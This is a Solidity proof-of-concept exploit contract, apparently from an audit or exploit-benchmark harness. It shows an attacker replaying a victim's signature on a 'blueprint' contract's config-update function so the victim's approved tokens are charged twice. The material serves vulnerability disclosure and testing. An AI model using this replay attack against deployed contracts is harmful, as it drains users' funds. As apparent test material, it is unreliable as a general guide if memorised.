// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L01_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    uint256 constant ATTACKER_PK = 0xA11CE;
    uint256 constant COST = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = vm.addr(ATTACKER_PK);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        bytes32 reqId = _createAgent(victim);
        string memory cfg = "updatedConfig";
        bytes memory sig = _signUpdate(cfg);

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, cfg, sig);
        uint256 balAfterAttacker = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfterAttacker, COST, "attacker did not charge victim");

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, cfg, sig);
        uint256 balAfterVictim = mockToken.balanceOf(victim);
        assertEq(balAfterAttacker - balAfterVictim, COST, "victim not charged twice");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address victim) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithToken(projectId, "proposal", workerAddress, "serverURL", address(mockToken));
    }

    function _signUpdate(string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
